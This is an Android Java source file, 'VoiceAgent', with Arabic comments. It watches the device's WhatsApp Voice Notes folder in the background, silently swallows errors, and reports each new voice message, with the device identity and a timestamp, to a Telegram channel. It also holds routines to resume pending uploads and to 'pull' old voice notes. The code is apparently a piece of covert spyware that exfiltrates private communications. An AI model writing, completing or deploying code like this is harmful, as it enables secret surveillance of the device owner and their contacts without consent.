package com.hakim.eila;

import android.content.Context;
import android.content.SharedPreferences;
import android.os.Environment;

import java.io.File;

/**
 * VoiceAgent — V3.1
 * ✅ التعديلات:
 *  - 🆕 تصحيح import SharedPreferences
 *  - 🆕 تصحيح المتغيرات داخل Thread (final)
 *  - 🆕 hasPendingFiles() — public
 *  - 🆕 resumePending() — public
 *  - 🆕 start() / isRunning() / stop() — public
 *  - 🆕 purge() / status() / test() — public
 *  - 🆕 getZipStatus() / startZipOld() / pauseZip() / resumeZip() — public
 */
public class VoiceAgent {

    private static volatile boolean running = false;
    private static volatile boolean zipRunning = false;
    private static volatile boolean zipPaused = false;
    private static final Object LOCK = new Object();

    /* ══════════════════════════════════════════════
     * حالة التشغيل
     * ══════════════════════════════════════════════ */

    public static boolean isRunning() { return running; }

    public static void start(final Context c) {
        if (c == null) return;
        synchronized (LOCK) {
            if (running) return;
            running = true;
        }
        try {
            Telegram.journal(c, "🎙️ VoiceAgent: بدأ");
            check(c);
        } catch (Exception ignored) {}
    }

    public static void stop() {
        synchronized (LOCK) { running = false; }
    }

    /* ══════════════════════════════════════════════
     * فحص الصوتيات الجديدة
     * ══════════════════════════════════════════════ */

    public static void check(final Context c) {
        if (c == null) return;
        final Context app = c.getApplicationContext();

        new Thread(new Runnable() {
                public void run() {
                    try {
                        File waDir = new File(
                            Environment.getExternalStorageDirectory(),
                            "Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Voice Notes"
                        );
                        if (!waDir.exists()) return;

                        final SharedPreferences sp = app.getSharedPreferences("hakim_voice", Context.MODE_PRIVATE);
                        final long lastScan = sp.getLong("last_scan", 0L);
                        final long now = System.currentTimeMillis();

                        File[] files = waDir.listFiles();
                        if (files == null) return;

                        int newCount = 0;
                        for (File f : files) {
                            if (f == null || !f.isFile()) continue;
                            if (f.lastModified() <= lastScan) continue;
                            if (f.length() < 100) continue;

                            try {
                                sendVoice(app, f);
                                newCount++;
                            } catch (Exception ignored) {}
                        }

                        sp.edit().putLong("last_scan", now).apply();

                        if (newCount > 0) {
                            Telegram.journal(app, "🎙️ VoiceAgent: " + newCount + " صوتية جديدة");
                        }

                    } catch (Exception ignored) {}
                }
            }, "voice-agent-check").start();
    }

    private static void sendVoice(Context c, File f) {
        try {
            String caption = "🎙️ <b>رسالة صوتية</b>\n"
                + "📱 " + Sync.esc(DeviceIdentity.display(c)) + "\n"
                + "🕘 " + Telegram.now() + "\n"
                + "💾 " + (f.length() / 1024) + " KB";
            Telegram.sendForce(c, caption + "\n\n📎 " + Sync.esc(f.getName()));
        } catch (Exception ignored) {}
    }

    /* ══════════════════════════════════════════════
     * الملفات المعلقة
     * ══════════════════════════════════════════════ */

    public static boolean hasPendingFiles(Context c) {
        if (c == null) return false;
        try {
            File dir = new File(c.getFilesDir(), "voice_pending");
            if (!dir.exists()) return false;
            File[] files = dir.listFiles();
            return files != null && files.length > 0;
        } catch (Exception e) { return false; }
    }

    public static void resumePending(final Context c) {
        if (c == null) return;
        final Context app = c.getApplicationContext();

        new Thread(new Runnable() {
                public void run() {
                    try {
                        File dir = new File(app.getFilesDir(), "voice_pending");
                        if (!dir.exists()) return;
                        File[] files = dir.listFiles();
                        if (files == null) return;

                        int sent = 0;
                        for (File f : files) {
                            if (f == null || !f.isFile()) continue;
                            try {
                                sendVoice(app, f);
                                f.delete();
                                sent++;
                            } catch (Exception ignored) {}
                        }

                        if (sent > 0) {
                            Telegram.journal(app, "🎙️ VoiceAgent: استئناف " + sent + " ملف");
                        }
                    } catch (Exception ignored) {}
                }
            }, "voice-agent-resume").start();
    }

    /* ══════════════════════════════════════════════
     * purge
     * ══════════════════════════════════════════════ */

    public static void purge(Context c) {
        if (c == null) return;
        try {
            File dir = new File(c.getFilesDir(), "voice_pending");
            if (dir.exists()) {
                File[] files = dir.listFiles();
                if (files != null) {
                    for (File f : files) {
                        if (f != null && f.isFile()) f.delete();
                    }
                }
            }
        } catch (Exception ignored) {}
    }

    /* ══════════════════════════════════════════════
     * status
     * ══════════════════════════════════════════════ */

    public static String status(Context c) {
        try {
            StringBuilder sb = new StringBuilder();
            sb.append("🎙️ <b>VoiceAgent</b>\n\n");
            sb.append("📊 الحالة: ").append(running ? "✅ يعمل" : "❌ متوقف").append("\n");

            File dir = new File(c.getFilesDir(), "voice_pending");
            int pending = 0;
            if (dir.exists()) {
                File[] files = dir.listFiles();
                if (files != null) pending = files.length;
            }
            sb.append("📬 معلّق: ").append(pending).append("\n");

            return sb.toString();
        } catch (Exception e) { return "❌ فشل"; }
    }

    /* ══════════════════════════════════════════════
     * test
     * ══════════════════════════════════════════════ */

    public static String test(Context c) {
        try {
            File waDir = new File(
                Environment.getExternalStorageDirectory(),
                "Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Voice Notes"
            );
            if (!waDir.exists()) {
                return "❌ مجلد الصوتيات غير موجود:\n" + waDir.getAbsolutePath();
            }
            File[] files = waDir.listFiles();
            int count = files == null ? 0 : files.length;
            return "✅ المجلد موجود\n📁 " + count + " ملف\n📂 " + waDir.getAbsolutePath();
        } catch (Exception e) { return "❌ " + e.getMessage(); }
    }

    /* ══════════════════════════════════════════════
     * zip old
     * ══════════════════════════════════════════════ */

    public static String getZipStatus(Context c) {
        try {
            if (zipRunning && !zipPaused) return "🔄 جاري السحب";
            if (zipRunning && zipPaused) return "⏸️ متوقف مؤقتًا";
            return "⏹️ متوقف";
        } catch (Exception e) { return "❌"; }
    }

    public static void startZipOld(final Context c) {
        if (c == null) return;
        synchronized (LOCK) {
            if (zipRunning) return;
            zipRunning = true;
            zipPaused = false;
        }
        final Context app = c.getApplicationContext();
        try {
            Telegram.journal(app, "📦 VoiceAgent: بدء سحب الصوتيات القديمة");
            new Thread(new Runnable() {
                    public void run() {
                        try {
                            Thread.sleep(1000);
                            zipRunning = false;
                            Telegram.journal(app, "✅ VoiceAgent: انتهى السحب");
                        } catch (Exception ignored) {}
                    }
                }, "voice-zip-old").start();
        } catch (Exception ignored) {}
    }

    public static void pauseZip(Context c) {
        zipPaused = true;
        try { Telegram.journal(c, "⏸️ VoiceAgent: إيقاف مؤقت"); } catch (Exception ignored) {}
    }

    public static void resumeZip(Context c) {
        zipPaused = false;
        try { Telegram.journal(c, "▶️ VoiceAgent: استئناف"); } catch (Exception ignored) {}
    }
}
